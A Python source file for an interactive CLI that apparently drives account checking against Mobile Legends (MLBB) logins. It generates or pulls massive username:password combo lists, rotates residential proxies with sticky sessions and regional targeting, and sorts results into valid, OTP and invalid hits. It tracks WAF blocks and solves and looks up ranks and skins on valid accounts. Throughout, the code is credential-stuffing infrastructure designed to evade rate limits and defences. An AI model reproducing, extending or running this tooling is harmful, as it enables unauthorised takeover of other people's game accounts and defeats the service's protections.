"""Native Windows/Linux interactive CLI proxy checker with Auto-Loop (no web/Induk/VPN)."""

from __future__ import annotations

import asyncio
import contextlib
import getpass
import gzip
import hashlib
import ipaddress
import json
import os
import random
import re
import secrets
import signal
import sqlite3
import ssl
import sys
import tempfile
import threading
import time
import urllib.error
import urllib.request
from pathlib import Path
from urllib.parse import quote, unquote, urlparse

BASE_DIR = Path(__file__).resolve().parent
if str(BASE_DIR) not in sys.path:
    sys.path.insert(0, str(BASE_DIR))

import old_browser_vpn as obv  # noqa: E402

try:
    from induk import gen_service as _gen_svc  # type: ignore
except Exception:
    _gen_svc = None

_SESSION_PLACEHOLDER_RE = re.compile(
    r"(?:\{(?:rand|random|sid|session)\}|<(?:sid|session)>|\[(?:rand|session)\])",
    re.I,
)
_STICKY_SUFFIX_RE = re.compile(r"((?:^|[-_])(?:session|sessid|sid)[-_])[a-z0-9]+(?=$|[-_])", re.I)
_SEA_PRIMARY = ("sg", "id", "my")
_LOCAL_API_URL = "http://local-cli.invalid"
_VALID_PROTOCOLS = ("auto", "http", "https", "socks5")
_CHUNK_THRESHOLD_BYTES = 2_500_000
_GEN_CFG_FILE = ".cli_gen_cfg.json"
_INDUK_PULL_CHUNK_MAX = 50_000
_SAFE_COMBO_LINE_RE = re.compile(r"^[A-Za-z0-9._@+-]{2,64}:[^\x00-\x20\x7f]{4,64}\Z")
_DONE_CACHE_LOCK = threading.Lock()
_DONE_CACHE: dict[str, dict] = {}


def _mask_token_display(tok: str) -> str:
    s = (tok or "").strip()
    if len(s) <= 10:
        return "***" if s else "(none)"
    return f"{s[:9]}***"


def _scrub_secret_text(text: str, secret: str = "") -> str:
    out = str(text or "")
    if secret and len(secret) >= 6:
        out = out.replace(secret, "***")
    out = re.sub(r"Bearer\s+\S+", "Bearer ***", out, flags=re.I)
    out = re.sub(r"gcli_[A-Za-z0-9_-]{8,}", "gcli_***", out)
    return out


def _is_local_or_private_host(host: str) -> bool:
    h = (host or "").strip("[]").lower()
    if h in ("localhost", "127.0.0.1", "::1"):
        return True
    try:
        ip = ipaddress.ip_address(h)
        cgnat = ipaddress.ip_network("100.64.0.0/10")
        return bool(ip.is_loopback or ip.is_private or (ip.version == 4 and ip in cgnat))
    except ValueError:
        return False


def normalize_induk_url(raw_url: str, *, allow_insecure_remote: bool = False) -> str:
    s = (raw_url or "").strip().rstrip("/")
    if not s or any(ord(c) < 32 for c in s):
        raise ValueError("URL Induk tidak valid")
    u = urlparse(s)
    scheme = (u.scheme or "").lower()
    if scheme not in ("http", "https") or not u.hostname:
        raise ValueError("URL Induk harus diawali https:// (atau http:// lokal)")
    if u.username or u.password or u.query or u.fragment:
        raise ValueError("URL Induk tidak boleh mengandung kredensial, query, atau fragment")
    if scheme == "http" and not _is_local_or_private_host(u.hostname) and not allow_insecure_remote:
        raise ValueError("Wajib pakai https:// untuk Induk remote agar token tidak bocor di jaringan")
    netloc = f"[{u.hostname}]" if ":" in u.hostname else u.hostname
    if u.port:
        netloc = f"{netloc}:{u.port}"
    base_path = u.path.rstrip("/")
    return f"{scheme}://{netloc}{base_path}"


class _NoRedirectHandler(urllib.request.HTTPRedirectHandler):
    def redirect_request(self, req, fp, code, msg, headers, newurl):
        return None


def _induk_gen_request(
    induk_url: str,
    token: str,
    method: str,
    path: str,
    payload: dict | None = None,
    *,
    allow_insecure_remote: bool = False,
    timeout_s: float = 30.0,
) -> dict:
    base = normalize_induk_url(induk_url, allow_insecure_remote=allow_insecure_remote)
    tok = (token or "").strip()
    if not tok or any(ord(c) < 32 for c in tok):
        raise ValueError("Token Induk Gen tidak valid")
    url = f"{base}{path}"
    data = json.dumps(payload).encode("utf-8") if payload is not None else None
    hdrs = {
        "Accept": "application/json",
        "Accept-Encoding": "gzip",
        "Authorization": f"Bearer {tok}",
        "User-Agent": "cli-proxy/1.0",
    }
    if data is not None:
        hdrs["Content-Type"] = "application/json"
    req = urllib.request.Request(url, data=data, headers=hdrs, method=method.upper())
    handlers: list[urllib.request.BaseHandler] = [_NoRedirectHandler()]
    if base.startswith("https://"):
        handlers.append(urllib.request.HTTPSHandler(context=ssl.create_default_context()))
    opener = urllib.request.build_opener(*handlers)
    try:
        with opener.open(req, timeout=timeout_s) as resp:
            raw_bytes = resp.read()
            if "gzip" in (resp.headers.get("Content-Encoding") or "").lower():
                raw_bytes = gzip.decompress(raw_bytes)
            raw = raw_bytes.decode("utf-8", errors="replace")
            obj = json.loads(raw) if raw else {}
            if not isinstance(obj, dict):
                raise RuntimeError("Respons Induk bukan objek JSON")
            return obj
    except urllib.error.HTTPError as he:
        detail = ""
        with contextlib.suppress(Exception):
            body = he.read().decode("utf-8", errors="replace")
            detail = str((json.loads(body) or {}).get("detail") or body)[:160]
        clean_d = _scrub_secret_text(detail, tok)
        raise RuntimeError(f"Induk HTTP {he.code}: {clean_d or he.reason}") from None
    except urllib.error.URLError as ue:
        raise RuntimeError(f"Gagal terhubung ke Induk: {_scrub_secret_text(str(ue.reason), tok)}") from None


def fetch_induk_gen_status(induk_url: str, token: str, *, allow_insecure_remote: bool = False) -> dict:
    return _induk_gen_request(
        induk_url,
        token,
        "GET",
        "/api/v1/gen/cli/status",
        allow_insecure_remote=allow_insecure_remote,
        timeout_s=12.0,
    )


def _load_saved_gen_cfg(cfg_path: Path) -> dict | None:
    env_url = (os.environ.get("CLI_INDUK_URL") or "").strip()
    env_tok = (os.environ.get("CLI_INDUK_TOKEN") or "").strip()
    if env_url and env_tok:
        return {"url": env_url, "token": env_tok, "allow_insecure_remote": False, "from_env": True}
    if not cfg_path.is_file():
        return None
    try:
        data = json.loads(cfg_path.read_text(encoding="utf-8"))
        if isinstance(data, dict) and data.get("url") and data.get("token"):
            return {
                "url": str(data["url"]).strip(),
                "token": str(data["token"]).strip(),
                "allow_insecure_remote": bool(data.get("allow_insecure_remote", False)),
                "from_env": False,
            }
    except Exception:
        return None
    return None


def _save_gen_cfg(cfg_path: Path, url: str, token: str, allow_insecure_remote: bool) -> None:
    cfg_path.parent.mkdir(parents=True, exist_ok=True)
    tmp_p = cfg_path.with_suffix(".tmp")
    payload = json.dumps(
        {"url": url, "token": token, "allow_insecure_remote": bool(allow_insecure_remote)},
        indent=2,
    )
    tmp_p.write_text(payload + "\n", encoding="utf-8")
    if os.name != "nt":
        with contextlib.suppress(OSError):
            os.chmod(tmp_p, 0o600)
    os.replace(tmp_p, cfg_path)
    if os.name != "nt":
        with contextlib.suppress(OSError):
            os.chmod(cfg_path, 0o600)


def _mask_proxy_display(proxy_url: str) -> str:
    """Return provider-tagged, password-masked preview string for CLI display."""
    p = urlparse(proxy_url)
    host = p.hostname or proxy_url
    low = host.lower()
    if "dataimpulse" in low or "__" in (p.username or ""):
        tag = "DataImpulse"
    elif "tprx." in low or "trueproxies" in low:
        tag = "TrueProxies"
    elif "proxyrack" in low:
        tag = "ProxyRack"
    else:
        tag = "Custom"
    usr = unquote(p.username) if p.username else ""
    auth = f"{usr[:10]}***@" if usr else ""
    port = f":{p.port}" if p.port else ""
    return f"{tag} · {p.scheme or 'http'}://{auth}{host}{port}"


def _step_header(step: str, title: str) -> None:
    print(f"\n  {obv.c(obv.CYAN)}{obv.BD}[{step}] {title}{obv.W}")
    print(f"  {obv.c(obv.GRAY)}{'-' * 52}{obv.W}")


def _fmt_size(n_bytes: int) -> str:
    if n_bytes >= 1024 * 1024:
        return f"{n_bytes / (1024 * 1024):.1f} MB"
    return f"{max(1, n_bytes // 1024)} KB"


class _SafeSigintGuard:
    """Graceful Ctrl+C handler: first SIGINT cancels cleanly; second debounces; third forces exit."""

    def __init__(self, loop: asyncio.AbstractEventLoop | None = None, session_task: asyncio.Task | None = None):
        self.loop = loop
        self.session_task = session_task
        self.stop_requested = False
        self._sig_count = 0
        self._prev_sigint = None

    def _handle_sigint(self, _signum, _frame) -> None:
        self._sig_count += 1
        self.stop_requested = True
        if self._sig_count == 1:
            obv.stats["status"] = "ABORTED"
            obv._SIG_COUNT = max(getattr(obv, "_SIG_COUNT", 0), 1)
            if not obv._cancel_main_loop_gracefully() and self.loop and self.session_task and not self.session_task.done():
                with contextlib.suppress(RuntimeError):
                    self.loop.call_soon_threadsafe(self.session_task.cancel)
            print(f"\n  {obv.c(obv.GOLD)}[!] Ctrl+C diterima — menyimpan progres & menutup browser dengan aman... (tekan Ctrl+C 2x lagi untuk paksa keluar){obv.W}", flush=True)
            return
        if self._sig_count == 2:
            # Debounce accidental double tap while browsers/files finish flushing
            return
        with contextlib.suppress(Exception):
            signal.signal(signal.SIGINT, signal.SIG_IGN)
        obv._emergency_cleanup()
        raise KeyboardInterrupt

    def __enter__(self) -> "_SafeSigintGuard":
        with contextlib.suppress(Exception):
            self._prev_sigint = signal.getsignal(signal.SIGINT)
            signal.signal(signal.SIGINT, self._handle_sigint)
        return self

    def __exit__(self, *_exc) -> None:
        if self._prev_sigint is not None:
            with contextlib.suppress(Exception):
                signal.signal(signal.SIGINT, self._prev_sigint)


def parse_proxy_line(raw: str, default_scheme: str = "http") -> str:
    """Normalize arbitrary proxy formats into scheme://[user:pass@]host:port."""
    s = (raw or "").strip().strip('"').strip("'")
    if not s or s.startswith("#"):
        return ""
    s = re.split(r"\s+#", s, maxsplit=1)[0].strip()
    if not s:
        return ""
    scheme_s = default_scheme if default_scheme in ("http", "https", "socks5", "socks5h") else "http"
    if "://" in s:
        try:
            u = urlparse(s)
            if u.scheme.lower() in ("http", "https", "socks5", "socks5h") and u.hostname and u.port:
                return s
        except Exception:
            return ""
        return ""
    if "\t" in s:
        s = s.replace("\t", ":")
    if ":" not in s and "," in s:
        s = s.replace(",", ":")
    low_s = s.lower()
    for pref in ("socks5h:", "socks5:", "https:", "http:"):
        if low_s.startswith(pref):
            scheme_s = pref[:-1]
            s = s[len(pref):].strip()
            break
    if "@" in s and not s.startswith("["):
        creds, hostpart = s.rsplit("@", 1)
        hp = hostpart.split("/", 1)[0].rsplit(":", 1)
        if len(hp) == 2 and hp[1].isdigit():
            host, port = hp[0].strip(), int(hp[1])
            up = creds.split(":", 1)
            usr, pwd = up[0].strip(), (up[1].strip() if len(up) > 1 else "")
            if host and 1 <= port <= 65535:
                if usr or pwd:
                    return f"{scheme_s}://{quote(usr, safe='{}')}:{quote(pwd, safe='{}')}@{host}:{port}"
                return f"{scheme_s}://{host}:{port}"
        return ""
    parts = s.split(":", 3)
    if len(parts) == 4 and parts[1].isdigit():
        host, port, usr, pwd = parts[0].strip(), int(parts[1]), parts[2].strip(), parts[3].strip()
        if host and 1 <= port <= 65535:
            return f"{scheme_s}://{quote(usr, safe='{}')}:{quote(pwd, safe='{}')}@{host}:{port}"
    if len(parts) == 4 and parts[3].isdigit() and not parts[1].isdigit():
        usr, pwd, host, port = parts[0].strip(), parts[1].strip(), parts[2].strip(), int(parts[3])
        if host and 1 <= port <= 65535:
            return f"{scheme_s}://{quote(usr, safe='{}')}:{quote(pwd, safe='{}')}@{host}:{port}"
    if len(parts) == 2 and parts[1].isdigit():
        host, port = parts[0].strip(), int(parts[1])
        if host and 1 <= port <= 65535:
            return f"{scheme_s}://{host}:{port}"
    return ""


def _is_dataimpulse_proxy(proxy_url: str) -> bool:
    """Return True if proxy_url targets DataImpulse (hostname or '__' user tag)."""
    try:
        p = urlparse(proxy_url)
        host = (p.hostname or "").lower()
        usr = unquote(p.username) if p.username is not None else ""
        return ("dataimpulse" in host) or ("__" in usr)
    except Exception:
        return "dataimpulse" in str(proxy_url or "").lower()


def _proxy_identity(proxy_url: str, protocol: str = "auto") -> tuple[str, int, str]:
    """Normalize a raw or minted proxy URL to (host, port, base_user) for avoid matching."""
    try:
        p = urlparse(proxy_url)
        host = (p.hostname or "").lower()
        scheme = (p.scheme or "http").lower()
        port = p.port
        is_tprx = ("tprx." in host) or ("trueproxies" in host)
        if is_tprx and protocol in ("http", "https", "socks5"):
            if protocol == "socks5":
                scheme = "socks5"
                if port in (8080, 8443):
                    port = 1080
            elif protocol == "https":
                scheme = "https"
                if port in (1080, 8080):
                    port = 8443
            elif protocol == "http":
                scheme = "http"
                if port in (1080, 8443):
                    port = 8080
        if port is None:
            port = 1080 if scheme in ("socks5", "socks5h") else (8443 if scheme == "https" else 8080)
        usr = unquote(p.username) if p.username is not None else ""
        if usr:
            if "dataimpulse" in host or "__" in usr:
                usr = re.sub(r"(?:__s|;sessid)\.[a-z0-9]+", "", usr, flags=re.I)
                usr = re.sub(r"__cr\.[a-z0-9,]+", "", usr, flags=re.I)
            elif is_tprx or "proxyrack" in host:
                usr = re.sub(r"(?:-rotate(?=-|$)|-session-[a-z0-9]+|-country-[a-z0-9]+)", "", usr, flags=re.I)
            else:
                usr = _SESSION_PLACEHOLDER_RE.sub("{sid}", usr)
                usr = _STICKY_SUFFIX_RE.sub(r"\g<1>{sid}", usr, count=1)
        return host, int(port), usr
    except Exception:
        return str(proxy_url or "").strip(), 0, ""


class LocalProxyPool:
    """In-memory proxy slot minter, rotator, and thread-safe lookup dispatcher (no web server)."""

    def __init__(self, proxies: list[str], protocol: str = "auto", region_mode: str = "all", lookup_enabled: bool = True):
        if not proxies:
            raise ValueError("Proxy list cannot be empty")
        self.protocol = protocol if protocol in _VALID_PROTOCOLS else "auto"
        def_s = self.protocol if self.protocol in ("http", "https", "socks5") else "http"
        self.proxies = list(dict.fromkeys(u for x in proxies if (u := parse_proxy_line(x, def_s))))
        if not self.proxies:
            raise ValueError("Proxy list cannot be empty")
        self.region_mode = "sea" if str(region_mode).lower() == "sea" else "all"
        self.lookup_enabled = bool(lookup_enabled)
        self._proxy_identities = [_proxy_identity(u, self.protocol) for u in self.proxies]
        self._lock = threading.Lock()
        self._rr = 0
        self._cc_rr = 0
        self._lk_rr = 0
        self._dm = None
        self._dm_init_err = ""

    def _mint_from_base(self, base: str, cc_pick: str) -> str:
        try:
            p = urlparse(base)
            host = (p.hostname or "").lower()
            h_fmt = f"[{p.hostname}]" if (p.hostname and ":" in p.hostname) else p.hostname
            usr = unquote(p.username) if p.username is not None else ""
            pwd = unquote(p.password) if p.password is not None else ""
            sid = secrets.token_hex(4)

            if usr and pwd and ("dataimpulse" in host or "__" in usr):
                clean_u = re.sub(r"(?:__s|;sessid)\.[a-z0-9]+", "", usr, flags=re.I)
                if self.region_mode == "sea" and not re.search(r"__cr\.[a-z0-9,]+", clean_u, flags=re.I):
                    clean_u = f"{clean_u}__cr.{cc_pick.lower()}"
                scheme = (p.scheme or "http").lower()
                port = p.port or (1080 if scheme in ("socks5", "socks5h") else (8443 if scheme == "https" else 823))
                return f"{scheme}://{quote(clean_u, safe='')};sessid.{sid}:{quote(pwd, safe='')}@{h_fmt}:{port}"

            is_tprx = ("tprx." in host) or ("trueproxies" in host)
            if usr and pwd and ("proxyrack" in host or is_tprx):
                clean_u = re.sub(r"(?:-rotate(?=-|$)|-session-[a-z0-9]+)", "", usr, flags=re.I)
                if not re.search(r"-country-[a-z0-9]+|-city-[a-z0-9_]+", clean_u, flags=re.I) and self.region_mode == "sea":
                    cc = cc_pick.lower() if is_tprx else cc_pick.upper()
                    clean_u = f"{clean_u}-country-{cc}"
                scheme = (p.scheme or "http").lower()
                port = p.port
                if is_tprx and self.protocol != "auto":
                    if self.protocol == "socks5":
                        scheme = "socks5"
                        if port in (8080, 8443):
                            port = 1080
                    elif self.protocol == "https":
                        scheme = "https"
                        if port in (1080, 8080):
                            port = 8443
                    elif self.protocol == "http":
                        scheme = "http"
                        if port in (1080, 8443):
                            port = 8080
                if port is None:
                    port = 1080 if scheme in ("socks5", "socks5h") else (8443 if scheme == "https" else 8080)
                return f"{scheme}://{quote(clean_u, safe='')}-session-{sid}:{quote(pwd, safe='')}@{h_fmt}:{port}"

            new_u = _SESSION_PLACEHOLDER_RE.sub(sid, usr) if usr else ""
            new_p = _SESSION_PLACEHOLDER_RE.sub(sid, pwd) if pwd else ""
            if new_u and new_u == usr and _STICKY_SUFFIX_RE.search(new_u):
                new_u = _STICKY_SUFFIX_RE.sub(rf"\g<1>{sid}", new_u, count=1)
            if (new_u != usr) or (new_p != pwd):
                scheme = (p.scheme or "http").lower()
                port = p.port or (1080 if scheme in ("socks5", "socks5h") else (8443 if scheme == "https" else 8080))
                if new_u or new_p:
                    return f"{scheme}://{quote(new_u, safe='')}:{quote(new_p, safe='')}@{h_fmt}:{port}"
                return f"{scheme}://{h_fmt}:{port}"
        except Exception:
            pass
        return base

    def mint(self, avoid: str = "") -> str:
        avoid_id = _proxy_identity(avoid, self.protocol) if avoid else None
        with self._lock:
            n_p = len(self.proxies)
            idx = self._rr % n_p
            if avoid and n_p > 1:
                if self.proxies[idx] == avoid or (avoid_id is not None and self._proxy_identities[idx] == avoid_id):
                    for step in range(1, n_p):
                        cand = (idx + step) % n_p
                        if self.proxies[cand] != avoid and self._proxy_identities[cand] != avoid_id:
                            idx = cand
                            break
                    else:
                        idx = (idx + 1) % n_p
            self._rr = (idx + 1) % max(1, n_p)
            base = self.proxies[idx]
            cc_pick = _SEA_PRIMARY[self._cc_rr % len(_SEA_PRIMARY)]
            if self.region_mode == "sea":
                self._cc_rr += 1
        return self._mint_from_base(base, cc_pick)

    def lookup_capable_proxies(self) -> list[str]:
        out: list[str] = []
        for raw in self.proxies:
            try:
                p = urlparse(raw)
                if (p.scheme or "").lower() in ("http", "https", "socks5", "socks5h") and p.hostname and not _is_dataimpulse_proxy(raw):
                    out.append(raw)
            except Exception:
                continue
        return out

    def _get_dm(self):
        if self._dm is not None or self._dm_init_err:
            return self._dm
        if not (obv.INFO_OK and obv.DeviceManager):
            self._dm_init_err = obv.INFO_IMPORT_ERR or "info.py unavailable"
            return None
        try:
            dev_path = obv.DEVICES_FILE if os.path.exists(obv.DEVICES_FILE) else str(BASE_DIR / "devices.txt")
            self._dm = obv.DeviceManager(dev_path)
            return self._dm
        except Exception as e:
            self._dm_init_err = str(e)
            return None

    def run_lookup_sync(self, guid: int, session: str, upas: str) -> dict | None:
        if not self.lookup_enabled or not guid or not session:
            return None
        cands = self.lookup_capable_proxies()
        if not cands:
            return None
        dm = self._get_dm()
        if dm is None or obv.get_full_upas_info is None:
            return None
        with self._lock:
            idx = self._lk_rr % len(cands)
            self._lk_rr = (idx + 1) % len(cands)
            cc_pick = _SEA_PRIMARY[self._cc_rr % len(_SEA_PRIMARY)]
            if self.region_mode == "sea":
                self._cc_rr += 1
        px = self._mint_from_base(cands[idx], cc_pick)
        if _is_dataimpulse_proxy(px):
            px = cands[idx]
        set_lk = getattr(obv, "set_lookup_proxy", None)
        if set_lk is None:
            with contextlib.suppress(Exception):
                import info as _info_mod
                set_lk = getattr(_info_mod, "set_lookup_proxy", None)
        if set_lk is None:
            return None
        prev = set_lk(px)
        try:
            return obv.get_full_upas_info(int(guid), str(session), dm, str(upas))
        except Exception:
            return None
        finally:
            set_lk(prev)

    async def handle_call(self, method: str, path: str, payload: dict | None) -> tuple[int, dict]:
        p = (path or "").split("?", 1)[0]
        if p == "/lease":
            cnt = max(1, min(128, int((payload or {}).get("count") or 1)))
            slots = [self.mint() for _ in range(cnt)]
            slot_modes = ["dataimpulse" if _is_dataimpulse_proxy(s) else "vpn" for s in slots]
            has_di = any(m == "dataimpulse" for m in slot_modes)
            has_vpn = any(m != "dataimpulse" for m in slot_modes)
            lease_mode = "hybrid" if (has_di and has_vpn) else ("dataimpulse" if has_di else "vpn")
            return 200, {
                "lease_id": "local-cli",
                "proxies": slots,
                "slot_modes": slot_modes,
                "mode": lease_mode,
                "metered": has_di,
                "expires_at": time.time() + 3600.0,
            }
        if p == "/heartbeat":
            modes = ["dataimpulse" if _is_dataimpulse_proxy(px) else "vpn" for px in self.proxies]
            has_di = any(m == "dataimpulse" for m in modes)
            has_vpn = any(m != "dataimpulse" for m in modes)
            hb_mode = "hybrid" if (has_di and has_vpn) else ("dataimpulse" if has_di else "vpn")
            return 200, {"ok": True, "mode": hb_mode, "expires_at": time.time() + 3600.0}
        if p == "/rotate":
            old_px = str((payload or {}).get("proxy") or "").strip()
            return 200, {"ok": True, "proxy": self.mint(avoid=old_px), "expires_at": time.time() + 3600.0}
        if p == "/release":
            return 200, {"ok": True}
        if p == "/api/v1/agent/lookup-valid":
            pl = payload or {}
            res = await asyncio.to_thread(
                self.run_lookup_sync,
                int(pl.get("guid") or 0),
                str(pl.get("session") or ""),
                str(pl.get("upas") or ""),
            )
            return 200, {"ok": True, "info_res": res}
        return 404, {"ok": False, "error": f"unsupported local path {p}"}


def generate_batch_file(
    out_file: Path,
    count: int,
    *,
    seen_db: Path,
    countries: list[str] | None = None,
    gender: str = "all",
) -> int:
    """Generate unique MLBB user:pass lines into out_file using names_db + SQLite dedup."""
    names_db = next(
        (
            p
            for p in (
                BASE_DIR / "induk" / "names_db.json",
                BASE_DIR / "names_db.json",
                Path(__file__).resolve().parent / "induk" / "names_db.json",
            )
            if p.is_file()
        ),
        None,
    )
    if _gen_svc is not None and names_db is not None:
        combos = _gen_svc.generate_combos(
            count,
            db_path=str(names_db),
            seen_db=str(seen_db),
            countries=countries or None,
            gender=gender,
        )
    else:
        names = obv.load_names()
        combos = []
        seen_db.parent.mkdir(parents=True, exist_ok=True)
        with sqlite3.connect(str(seen_db)) as conn:
            conn.execute("CREATE TABLE IF NOT EXISTS seen (u TEXT PRIMARY KEY)")
            for _ in range(max(count * 12, 2000)):
                if len(combos) >= count:
                    break
                u, pw = obv.random_username(names)
                k = u.lower()
                if conn.execute("INSERT OR IGNORE INTO seen(u) VALUES (?)", (k,)).rowcount:
                    combos.append(f"{u}:{pw}")
            conn.commit()
    out_file.parent.mkdir(parents=True, exist_ok=True)
    tmp_p = out_file.with_suffix(".tmp")
    tmp_p.write_text("\n".join(combos) + ("\n" if combos else ""), encoding="utf-8")
    os.replace(tmp_p, out_file)
    return len(combos)


def generate_batch_file_induk(
    out_file: Path,
    count: int,
    *,
    induk_url: str,
    token: str,
    countries: list[str] | None = None,
    gender: str = "all",
    allow_insecure_remote: bool = False,
) -> tuple[int, int]:
    """Pull deduplicated MLBB combos from Induk's global combo_seen.db and save atomically."""
    want = max(1, min(200_000, int(count)))
    clean_rows: list[str] = []
    seen_local: set[str] = set()
    last_seen_total = 0

    while len(clean_rows) < want:
        chunk_req = min(_INDUK_PULL_CHUNK_MAX, want - len(clean_rows))
        res = _induk_gen_request(
            induk_url,
            token,
            "POST",
            "/api/v1/gen/cli/pull",
            {
                "count": chunk_req,
                "countries": countries or None,
                "gender": gender or "all",
            },
            allow_insecure_remote=allow_insecure_remote,
            timeout_s=45.0,
        )
        last_seen_total = int(res.get("seen_total") or last_seen_total)
        raw_combos = res.get("combos")
        if not isinstance(raw_combos, list) or not raw_combos:
            break
        added_here = 0
        for item in raw_combos:
            ln = str(item or "").strip()
            if not _SAFE_COMBO_LINE_RE.fullmatch(ln):
                continue
            k = ln.split(":", 1)[0].lower()
            if k in seen_local:
                continue
            seen_local.add(k)
            clean_rows.append(ln)
            added_here += 1
            if len(clean_rows) >= want:
                break
        if added_here == 0 or len(raw_combos) < chunk_req:
            break

    out_file.parent.mkdir(parents=True, exist_ok=True)
    tmp_p = out_file.with_suffix(".tmp")
    tmp_p.write_text("\n".join(clean_rows) + ("\n" if clean_rows else ""), encoding="utf-8")
    os.replace(tmp_p, out_file)
    return len(clean_rows), last_seen_total


def _get_done_cached(output_dir: Path) -> set[str]:
    """Incrementally maintain and cache the checked-account key set for output_dir."""
    out_key = str(output_dir.resolve())
    done_files = (obv.FILES["VALID"], obv.FILES["OTP"], obv.FILES["INVALID"], ".done_valid.txt")
    with _DONE_CACHE_LOCK:
        entry = _DONE_CACHE.get(out_key)
        if entry is None:
            entry = {"done": set(), "files": {}}
            _DONE_CACHE[out_key] = entry
        files_meta: dict[str, tuple[int, int, int]] = entry["files"]
        done_set: set[str] = entry["done"]
        need_rebuild = False
        for fn in done_files:
            fp = output_dir / fn
            prev = files_meta.get(fn)
            if not fp.is_file():
                if prev is not None and prev[0] > 0:
                    need_rebuild = True
                    break
                continue
            try:
                st = fp.stat()
            except OSError:
                continue
            if prev is not None:
                prev_size, prev_mtime_ns, _ = prev
                if st.st_size < prev_size or (st.st_size == prev_size and st.st_mtime_ns != prev_mtime_ns):
                    need_rebuild = True
                    break
        if need_rebuild:
            done_set.clear()
            files_meta.clear()
        for fn in done_files:
            fp = output_dir / fn
            if not fp.is_file():
                files_meta.pop(fn, None)
                continue
            try:
                st = fp.stat()
            except OSError:
                continue
            prev = files_meta.get(fn)
            if prev is not None and prev[0] == st.st_size and prev[1] == st.st_mtime_ns:
                continue
            start_off = prev[2] if (prev is not None and st.st_size >= prev[2]) else 0
            try:
                with fp.open("rb") as fh:
                    fh.seek(start_off)
                    at_start = (start_off == 0)
                    new_off = start_off
                    while True:
                        raw_b = fh.readline()
                        if not raw_b:
                            break
                        ln = raw_b.decode("utf-8", errors="ignore")
                        if at_start:
                            ln = ln.lstrip("\ufeff")
                            at_start = False
                        nk = obv._extract_done_norm_key(ln, fn)
                        if nk:
                            done_set.add(nk)
                        if raw_b.endswith(b"\n"):
                            new_off = fh.tell()
                files_meta[fn] = (int(st.st_size), int(st.st_mtime_ns), int(new_off))
            except OSError:
                pass
        return set(done_set)


def _parse_unchecked_combos(combo_file: Path, output_dir: Path) -> list[tuple[str, str]]:
    """Parse unique `user:pass` pairs from combo_file excluding already-checked accounts."""
    if not combo_file.is_file():
        return []
    done = _get_done_cached(output_dir)
    seen: set[str] = set()
    items: list[tuple[str, str]] = []
    with combo_file.open("r", encoding="utf-8-sig", errors="ignore") as fh:
        for raw in fh:
            ln = raw.strip()
            if not ln or ln.startswith("#") or ":" not in ln:
                continue
            u, pw = ln.split(":", 1)
            u, pw = u.strip(), pw.strip()
            if not u or not pw:
                continue
            k = obv._norm_combo_key(u, pw)
            if k in seen:
                continue
            seen.add(k)
            if k not in done:
                items.append((u, pw))
    return items


def _unchecked_count(combo_file: Path, output_dir: Path) -> int:
    return len(_parse_unchecked_combos(combo_file, output_dir))


def _combo_file_fingerprint(combo_file: Path, output_dir: Path) -> dict[str, object]:
    st = combo_file.stat()
    with combo_file.open("rb") as fh:
        hdr_hash = hashlib.sha256(fh.read(4096)).hexdigest()
    return {
        "path": str(combo_file.resolve()),
        "size": int(st.st_size),
        "mtime_ns": int(st.st_mtime_ns),
        "header_hash": hdr_hash,
        "output_dir": str(output_dir.resolve()),
    }


def _read_cursor_offset(cursor_file: Path, fp_meta: dict[str, object]) -> int:
    if not cursor_file.is_file():
        return 0
    try:
        data = json.loads(cursor_file.read_text(encoding="utf-8"))
        if not isinstance(data, dict):
            return 0
        if all(data.get(k) == fp_meta[k] for k in ("path", "size", "mtime_ns", "header_hash", "output_dir")):
            off = int(data.get("offset") or 0)
            if 0 <= off <= int(fp_meta["size"]):  # type: ignore[arg-type]
                return off
    except Exception:
        pass
    return 0


def _save_cursor_offset(cursor_file: Path, fp_meta: dict[str, object], offset: int) -> None:
    cursor_file.parent.mkdir(parents=True, exist_ok=True)
    tmp_p = cursor_file.with_suffix(".tmp")
    payload = dict(fp_meta)
    payload["offset"] = max(0, int(offset))
    tmp_p.write_text(json.dumps(payload, separators=(",", ":")), encoding="utf-8")
    os.replace(tmp_p, cursor_file)


def _write_unchecked_chunk(
    combo_file: Path,
    chunk_file: Path,
    output_dir: Path,
    limit: int,
    *,
    cursor_file: Path | None = None,
    start_offset: int | None = None,
    persist_cursor: bool = True,
    out_next_offset: list[int] | None = None,
) -> int:
    """Stream up to `limit` unchecked lines from a large combo_file using an O(1) byte-offset cursor."""
    if not combo_file.is_file():
        return 0
    done = _get_done_cached(output_dir)
    c_file = cursor_file or (chunk_file.parent / ".cli_file_cursor.json")
    fp_meta = _combo_file_fingerprint(combo_file, output_dir)
    cur_offset = max(0, int(start_offset)) if start_offset is not None else _read_cursor_offset(c_file, fp_meta)

    picked: list[str] = []
    seen_slice: set[str] = set()
    with combo_file.open("rb") as fh:
        fh.seek(cur_offset)
        at_start = (cur_offset == 0)
        while len(picked) < limit:
            raw_b = fh.readline()
            if not raw_b:
                break
            ln = raw_b.decode("utf-8", errors="ignore")
            if at_start:
                ln = ln.lstrip("\ufeff")
                at_start = False
            ln = ln.strip()
            if not ln or ln.startswith("#") or ":" not in ln:
                continue
            u, pw = ln.split(":", 1)
            u, pw = u.strip(), pw.strip()
            if not u or not pw:
                continue
            k = obv._norm_combo_key(u, pw)
            if k in done or k in seen_slice:
                continue
            seen_slice.add(k)
            picked.append(f"{u}:{pw}")
        end_offset = fh.tell()

    if out_next_offset is not None:
        out_next_offset[:] = [end_offset]
    if persist_cursor:
        with contextlib.suppress(OSError):
            _save_cursor_offset(c_file, fp_meta, end_offset)

    if not picked:
        return 0
    chunk_file.parent.mkdir(parents=True, exist_ok=True)
    tmp_p = chunk_file.with_suffix(".tmp")
    tmp_p.write_text("\n".join(picked) + "\n", encoding="utf-8")
    os.replace(tmp_p, chunk_file)
    return len(picked)


def _reset_obv_state_for_loop() -> None:
    """Reset per-batch globals in old_browser_vpn cleanly before the next Auto-Loop batch."""
    obv.stats.update({
        "valid": 0, "invalid": 0, "otp": 0, "error": 0, "waf": 0,
        "checked": 0, "total": 0, "start": 0.0, "waf_solved": 0, "waf_blocked": 0,
        "proxy_ctx": 0,
        "rank_mythic": 0, "rank_legend": 0, "rank_epic": 0, "rank_other": 0,
        "peak_skins": 0, "peak_lvl": 0,
        "proxy_label": "None", "workers": 0, "workers_total": 0, "status": "RUNNING", "exit_reason": "",
        "bytes_used": 0, "bytes_tx": 0, "bytes_rx": 0, "proxy_mode": "dataimpulse", "lookup_pending": 0,
    })
    obv._PERF.reset()
    obv._LIVE_LOGS.clear()
    obv._TOP_HITS.clear()
    obv._PROXY_LOAD.clear()
    obv._PROXY_FAILS.clear()
